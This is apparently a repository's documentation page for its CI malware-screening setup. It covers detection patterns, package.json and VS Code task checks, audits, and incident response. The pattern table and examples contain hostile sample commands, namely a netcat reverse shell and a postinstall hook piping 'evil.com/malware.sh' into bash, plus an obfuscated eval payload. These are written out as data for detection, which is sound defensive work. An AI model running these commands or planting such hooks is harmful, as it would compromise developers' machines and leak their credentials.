# Malware Screening & Security Automation

Velo employs comprehensive automated security scanning to protect against supply chain attacks, malicious dependencies, and code injection.

## Overview

Every pull request and dependency change triggers automated security checks that scan for:

- Typosquatting attacks
- Obfuscated malicious code
- Supply chain compromises
- Credential theft patterns
- Hidden Unicode exploits
- Crypto miners and keyloggers

## Automated Checks

### 1. Malware Pattern Detection

**What it scans:**
- All JavaScript/TypeScript source files
- All `package.json` files
- `.vscode/tasks.json` configurations
- Rust source files (contracts)

**Patterns detected:**

| Pattern | Description | Example |
|---------|-------------|---------|
| `hidden_code_whitespace` | Code hidden after long whitespace | 200+ spaces then malicious code |
| `injected_global_loader` | Known global injection patterns | `global[i] = malicious` |
| `eval_obfuscation` | Obfuscated eval usage | `eval(atob("base64code"))` |
| `unicode_escape_abuse` | Excessive Unicode escapes | `\u0065\u0076\u0061\u006c(...)` |
| `homoglyph_attack` | Cyrillic characters in code | `const rеquire = ...` (Cyrillic 'е') |
| `crypto_miner` | Cryptocurrency miner signatures | `cryptonight`, `xmrig` patterns |
| `keylogger` | Keystroke capture patterns | `keypress` + `upload` |
| `reverse_shell` | Shell command execution | `nc -e /bin/bash` |
| `credential_theft` | Environment variable exfiltration | `process.env` + network call |
| `dns_tunnel` | DNS-based data exfiltration | Long base64 in DNS queries |
| `misspelled_package` | Typosquatting attempts | `@penapitools` vs `@openapitools` |
| `malicious_lifecycle_hook` | Suspicious install scripts | `postinstall: curl ... | bash` |

### 2. Package.json Inspection

**Script checks:**
```json
{
  "scripts": {
    "postinstall": "curl evil.com/malware.sh | bash"  // ❌ BLOCKED
  }
}
```

**Dangerous patterns:**
- Lifecycle hooks with `curl`/`wget`
- Scripts calling remote APIs
- Unexpected entry points (dist/setup.js)
- Shell execution in preinstall/postinstall

**Dependency checks:**
- Typosquatted package names
- Misspelled popular packages
- Suspicious package scopes

### 3. VS Code Task Inspection

Scans `.vscode/tasks.json` for:
- Remote code execution
- Credential harvesting
- Network exfiltration

### 4. npm audit

Checks for known CVEs in dependencies:
```bash
npm audit --audit-level=moderate
```

**Blocking criteria:**
- Critical vulnerabilities (CVSS 9.0+)
- Known exploits with public PoC
- Remote code execution vulnerabilities

### 5. cargo audit (Rust Contracts)

Checks Soroban contracts for:
- Known vulnerabilities in Rust crates
- Supply chain compromises
- Outdated dependencies with security patches

## Workflow

### On Pull Request

1. **Automatic trigger** when PR modifies:
   - `package*.json`
   - `Cargo.toml`
   - Any `.js`, `.ts`, or `.rs` files
   - Workflow files

2. **Scan execution:**
   - Pattern matching across all source
   - Dependency vulnerability check
   - JSON config inspection

3. **Results:**
   - ✅ **Pass:** PR can be merged
   - ❌ **Fail:** PR blocked, comment posted with findings

4. **Review:**
   - Maintainer reviews findings
   - False positives require manual override
   - True positives require code change

### On Push to Main

Same checks run on direct pushes to catch any bypassed PRs.

### Manual Trigger

Workflow can be triggered manually via GitHub Actions UI for ad-hoc scans.

## Interpreting Results

### Example Finding

```
🚨 apps/api/src/lib/suspicious.js:42
   Pattern: eval_obfuscation
   eval(Buffer.from('Y29uc29sZS5sb2co', 'base64'))
```

**What it means:**
- File: `apps/api/src/lib/suspicious.js`
- Line: 42
- Issue: Base64-encoded string passed to eval()
- Risk: Could execute arbitrary code

### False Positives

Some legitimate code may trigger warnings:

**Example:** Testing framework using eval
```javascript
// Legitimate test code
const testResult = eval(userProvidedTestCase);
```

**How to handle:**
1. Comment on PR explaining the false positive
2. Request maintainer review
3. If approved, maintainer manually merges

**Prevention:**
- Use `Function()` constructor instead of `eval()` where possible
- Add comments explaining necessary eval usage
- Isolate eval usage to dedicated test files

## Adding New Patterns

To add custom malware detection patterns:

1. Edit `.github/workflows/malware-screening.yml`

2. Add to `SUSPICIOUS_PATTERNS` dict:
```python
SUSPICIOUS_PATTERNS = {
    'your_pattern_name': r'regex_pattern_here',
    # ...
}
```

3. Test locally:
```bash
python3 .github/scripts/scan-malware.py
```

4. Submit PR with new pattern

## Local Scanning

To run malware scan locally before pushing:

```bash
# Install Python dependencies (if any)
pip install -r .github/requirements.txt

# Run scan
python3 << 'EOF'
# [Copy scan script from workflow]
EOF
```

Or trigger the workflow manually in GitHub Actions.

## Continuous Monitoring

### Dependabot

Automatically creates PRs for:
- Dependency updates with security patches
- Known CVE fixes
- Major version updates

### Security Advisories

GitHub automatically alerts on:
- Vulnerabilities in dependencies
- Malicious packages
- Supply chain compromises

Subscribe to notifications:
1. Watch repository
2. Enable "Security alerts" in notification settings

## Incident Response

If malware is detected:

### 1. Immediate Actions
- PR blocked automatically
- Comment posted with details
- Maintainers notified via GitHub

### 2. Investigation
- Review the specific pattern match
- Determine if false positive or real threat
- Check dependency source and history

### 3. Remediation
- Remove malicious code/dependency
- Update to safe version
- Document in PR comment

### 4. Prevention
- Add pattern to blocklist
- Review similar dependencies
- Audit recent merges

## Best Practices for Contributors

### ✅ Do

- Use reputable, well-maintained packages
- Pin exact versions in package.json
- Review dependency source code when suspicious
- Run `npm audit` locally before committing
- Use official package registries (npm, crates.io)
- Check package download counts and GitHub stars

### ❌ Don't

- Install packages from unknown sources
- Use `--force` to bypass audit warnings
- Ignore security warnings
- Copy-paste code from untrusted sources
- Use `eval()` or `Function()` with user input
- Add lifecycle hooks with network calls

## References

- [npm Security Best Practices](https://docs.npmjs.com/security-best-practices)
- [OWASP Supply Chain Security](https://owasp.org/www-project-dependency-check/)
- [GitHub Security Features](https://docs.github.com/en/code-security)
- [Soroban Security Audit Guide](https://soroban.stellar.org/docs/security)

## Related Documentation

- [Security Policy](../SECURITY.md)
- [Contributing Guidelines](../CONTRIBUTING.md)
- [Development Setup](development.md)
